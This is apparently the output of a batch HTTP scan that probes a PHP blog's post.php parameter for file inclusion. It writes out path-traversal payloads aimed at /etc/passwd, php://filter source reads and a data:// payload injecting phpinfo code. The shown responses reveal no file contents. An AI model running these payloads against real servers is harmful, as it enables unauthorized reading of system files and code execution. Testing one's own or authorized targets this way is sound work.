<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Blockchain Technology Explained</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navba
... (truncated)

--- Request #32 ---
Path: /post.php?id=Future-of-AI&php://filter/convert.base64-encode/resource=post
Status: 200
Size: 7554 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7554


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Future of Artificial Intelligence.</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar na
... (truncated)

--- Request #25 ---
Path: /post.php?id=Advances-in-Renewable-Energy&../etc/passwd
Status: 200
Size: 7987 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7987


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Advances in Renewable Energy</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-e
... (truncated)

--- Request #26 ---
Path: /post.php?id=Advances-in-Renewable-Energy&php://filter/convert.base64-encode/resource=post
Status: 200
Size: 7987 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7987


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Advances in Renewable Energy</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-e
... (truncated)

--- Request #27 ---
Path: /post.php?id=Advances-in-Renewable-Energy&..%2f..%2fetc%2fpasswd
Status: 200
Size: 7987 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7987


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Advances in Renewable Energy</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-e
... (truncated)

--- Request #28 ---
Path: /post.php?id=Advances-in-Renewable-Energy&%2e%2e%2f%2e%2e%2fetc%2fpasswd
Status: 200
Size: 7987 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7987


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Advances in Renewable Energy</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-e
... (truncated)

--- Request #29 ---
Path: /post.php?id=Advances-in-Renewable-Energy&php://filter/read=convert.base64-encode/resource=/etc/passwd
Status: 200
Size: 7987 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7987


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Advances in Renewable Energy</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-e
... (truncated)

--- Request #30 ---
Path: /post.php?id=Advances-in-Renewable-Energy&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B
Status: 200
Size: 7987 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7987


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Advances in Renewable Energy</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-e
... (truncated)

--- Request #33 ---
Path: /post.php?id=Future-of-AI&..%2f..%2fetc%2fpasswd
Status: 200
Size: 7554 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7554


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Future of Artificial Intelligence.</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar na
... (truncated)

--- Request #31 ---
Path: /post.php?id=Future-of-AI&../etc/passwd
Status: 200
Size: 7554 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7554


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Future of Artificial Intelligence.</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar na
... (truncated)

--- Request #34 ---
Path: /post.php?id=Future-of-AI&%2e%2e%2f%2e%2e%2fetc%2fpasswd
Status: 200
Size: 7554 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7554


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Future of Artificial Intelligence.</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar na
... (truncated)

--- Request #35 ---
Path: /post.php?id=Future-of-AI&php://filter/read=convert.base64-encode/resource=/etc/passwd
Status: 200
Size: 7554 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7554


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Future of Artificial Intelligence.</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar na
... (truncated)

--- Request #36 ---
Path: /post.php?id=Future-of-AI&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B
Status: 200
Size: 7554 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7554


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Future of Artificial Intelligence.</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar na
... (truncated)

--- Request #37 ---
Path: /post.php?id=ScriptKiddie-v2&../etc/passwd
Status: 200
Size: 8652 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 8633


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Script Kiddie Strikes Back: But Not for Long!</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class
... (truncated)

Regexp Match [Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice]:
  94 |     </p>
  95 |     <img style="max-height: 600px;" src="static/images/ScriptKiddie-v2-2.webp" alt="Baffled Hacker Illustration" class="img-fluid mb-4">
  96 |     <p>
  97 >         Notice the confusion and utter disbelief on their digital face as our systems lock them out.
                ^~~~~~~                                                                                    
  98 |     </p>
  99 |     <h2>A Secure Future</h2>
 100 |     <p>


--- Request #38 ---
Path: /post.php?id=ScriptKiddie-v2&php://filter/convert.base64-encode/resource=post
Status: 200
Size: 8652 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 8633


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Script Kiddie Strikes Back: But Not for Long!</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class
... (truncated)

Regexp Match [Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice]:
  94 |     </p>
  95 |     <img style="max-height: 600px;" src="static/images/ScriptKiddie-v2-2.webp" alt="Baffled Hacker Illustration" class="img-fluid mb-4">
  96 |     <p>
  97 >         Notice the confusion and utter disbelief on their digital face as our systems lock them out.
                ^~~~~~~                                                                                    
  98 |     </p>
  99 |     <h2>A Secure Future</h2>
 100 |     <p>


--- Request #39 ---
Path: /post.php?id=ScriptKiddie-v2&..%2f..%2fetc%2fpasswd
Status: 200
Size: 8652 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 8633


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Script Kiddie Strikes Back: But Not for Long!</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class
... (truncated)

Regexp Match [Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice]:
  94 |     </p>
  95 |     <img style="max-height: 600px;" src="static/images/ScriptKiddie-v2-2.webp" alt="Baffled Hacker Illustration" class="img-fluid mb-4">
  96 |     <p>
  97 >         Notice the confusion and utter disbelief on their digital face as our systems lock them out.
                ^~~~~~~                                                                                    
  98 |     </p>
  99 |     <h2>A Secure Future</h2>
 100 |     <p>


--- Request #40 ---
Path: /post.php?id=ScriptKiddie-v2&%2e%2e%2f%2e%2e%2fetc%2fpasswd
Status: 200
Size: 8652 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 8633


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Script Kiddie Strikes Back: But Not for Long!</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class
... (truncated)

Regexp Match [Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice]:
  94 |     </p>
  95 |     <img style="max-height: 600px;" src="static/images/ScriptKiddie-v2-2.webp" alt="Baffled Hacker Illustration" class="img-fluid mb-4">
  96 |     <p>
  97 >         Notice the confusion and utter disbelief on their digital face as our systems lock them out.
                ^~~~~~~                                                                                    
  98 |     </p>
  99 |     <h2>A Secure Future</h2>
 100 |     <p>


--- Request #41 ---
Path: /post.php?id=ScriptKiddie-v2&php://filter/read=convert.base64-encode/resource=/etc/passwd
Status: 200
Size: 8652 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 8633


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Script Kiddie Strikes Back: But Not for Long!</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class
... (truncated)

Regexp Match [Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice]:
  94 |     </p>
  95 |     <img style="max-height: 600px;" src="static/images/ScriptKiddie-v2-2.webp" alt="Baffled Hacker Illustration" class="img-fluid mb-4">
  96 |     <p>
  97 >         Notice the confusion and utter disbelief on their digital face as our systems lock them out.
                ^~~~~~~                                                                                    
  98 |     </p>
  99 |     <h2>A Secure Future</h2>
 100 |     <p>


--- Request #42 ---
Path: /post.php?id=ScriptKiddie-v2&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B
Status: 200
Size: 8652 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 8633


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Script Kiddie Strikes Back: But Not for Long!</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class
... (truncated)

Regexp Match [Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice]:
  94 |     </p>
  95 |     <img style="max-height: 600px;" src="static/images/ScriptKiddie-v2-2.webp" alt="Baffled Hacker Illustration" class="img-fluid mb-4">
  96 |     <p>
  97 >         Notice the confusion and utter disbelief on their digital face as our systems lock them out.
                ^~~~~~~                                                                                    
  98 |     </p>
  99 |     <h2>A Secure Future</h2>
 100 |     <p>


--- Request #43 ---
Path: /post.php?id=EternalBlue&../etc/passwd
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navba
... (truncated)

--- Request #44 ---
Path: /post.php?id=EternalBlue&php://filter/convert.base64-encode/resource=post
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navba
... (truncated)

--- Request #45 ---
Path: /post.php?id=EternalBlue&..%2f..%2fetc%2fpasswd
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navba
... (truncated)

--- Request #46 ---
Path: /post.php?id=EternalBlue&%2e%2e%2f%2e%2e%2fetc%2fpasswd
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navba
... (truncated)

--- Request #47 ---
Path: /post.php?id=EternalBlue&php://filter/read=convert.base64-encode/resource=/etc/passwd
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navba
... (truncated)

--- Request #48 ---
Path: /post.php?id=EternalBlue&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navba
... (truncated)


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /post.php?id=php://filter/convert.base64-enco...   200      22        
[info] 1      /post.php?id=../etc/passwd                         200      37        
[info] 7      /post.php?id=The-Importance-of-Cybersecurity&...   200      7986      
[info] 10     /post.php?id=The-Importance-of-Cybersecurity&...   200      7986      
[info] 4      /post.php?id=%2e%2e%2f%2e%2e%2fetc%2fpasswd        200      37        
[info] 3      /post.php?id=..%2f..%2fetc%2fpasswd                200      37        
[info] 5      /post.php?id=php://filter/read=convert.base64...   200      22        
[info] 6      /post.php?id=data://text/plain;base64,PD9waHA...   200      22        
[info] 8      /post.php?id=The-Importance-of-Cybersecurity&...   200      7986      
[info] 9      /post.php?id=The-Importance-of-Cybersecurity&...   200      7986      
[info] 11     /post.php?id=The-Importance-of-Cybersecurity&...   200      7986      
[info] 12     /post.php?id=The-Importance-of-Cybersecurity&...   200      7986      
[info] 14     /post.php?id=Introduction-to-Machine-Learning...   200      7874      
[info] 13     /post.php?id=Introduction-to-Machine-Learning...   200      7874      
[info] 15     /post.php?id=Introduction-to-Machine-Learning...   200      7874      
[info] 16     /post.php?id=Introduction-to-Machine-Learning...   200      7874      
[info] 17     /post.php?id=Introduction-to-Machine-Learning...   200      7874      
[info] 18     /post.php?id=Introduction-to-Machine-Learning...   200      7874      
[info] 19     /post.php?id=Blockchain-Technology&../etc/passwd   200      7721      
[info] 20     /post.php?id=Blockchain-Technology&php://filt...   200      7721      
[info] 21     /post.php?id=Blockchain-Technology&..%2f..%2f...   200      7721      
[info] 22     /post.php?id=Blockchain-Technology&%2e%2e%2f%...   200      7721      
[info] 23     /post.php?id=Blockchain-Technology&php://filt...   200      7721      
[info] 24     /post.php?id=Blockchain-Technology&data://tex...   200      7721      
[info] 32     /post.php?id=Future-of-AI&php://filter/conver...   200      7554      
[info] 25     /post.php?id=Advances-in-Renewable-Energy&../...   200      7987      
[info] 26     /post.php?id=Advances-in-Renewable-Energy&php...   200      7987      
[info] 27     /post.php?id=Advances-in-Renewable-Energy&..%...   200      7987      
[info] 28     /post.php?id=Advances-in-Renewable-Energy&%2e...   200      7987      
[info] 29     /post.php?id=Advances-in-Renewable-Energy&php...   200      7987      
[info] 30     /post.php?id=Advances-in-Renewable-Energy&dat...   200      7987      
[info] 33     /post.php?id=Future-of-AI&..%2f..%2fetc%2fpasswd   200      7554      
[info] 31     /post.php?id=Future-of-AI&../etc/passwd            200      7554      
[info] 34     /post.php?id=Future-of-AI&%2e%2e%2f%2e%2e%2fe...   200      7554      
[info] 35     /post.php?id=Future-of-AI&php://filter/read=c...   200      7554      
[info] 36     /post.php?id=Future-of-AI&data://text/plain;b...   200      7554      
[info] 37     /post.php?id=ScriptKiddie-v2&../etc/passwd         200      8652      
[info] 38     /post.php?id=ScriptKiddie-v2&php://filter/con...   200      8652      
[info] 39     /post.php?id=ScriptKiddie-v2&..%2f..%2fetc%2f...   200      8652      
[info] 40     /post.php?id=ScriptKiddie-v2&%2e%2e%2f%2e%2e%...   200      8652      
[info] 41     /post.php?id=ScriptKiddie-v2&php://filter/rea...   200      8652      
[info] 42     /post.php?id=ScriptKiddie-v2&data://text/plai...   200      8652      
[info] 43     /post.php?id=EternalBlue&../etc/passwd             200      7600      
[info] 44     /post.php?id=EternalBlue&php://filter/convert...   200      7600      
[info] 45     /post.php?id=EternalBlue&..%2f..%2fetc%2fpasswd    200      7600      
[info] 46     /post.php?id=EternalBlue&%2e%2e%2f%2e%2e%2fet...   200      7600      
[info] 47     /post.php?id=EternalBlue&php://filter/read=co...   200      7600      
[info] 48     /post.php?id=EternalBlue&data://text/plain;ba...   200      7600      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
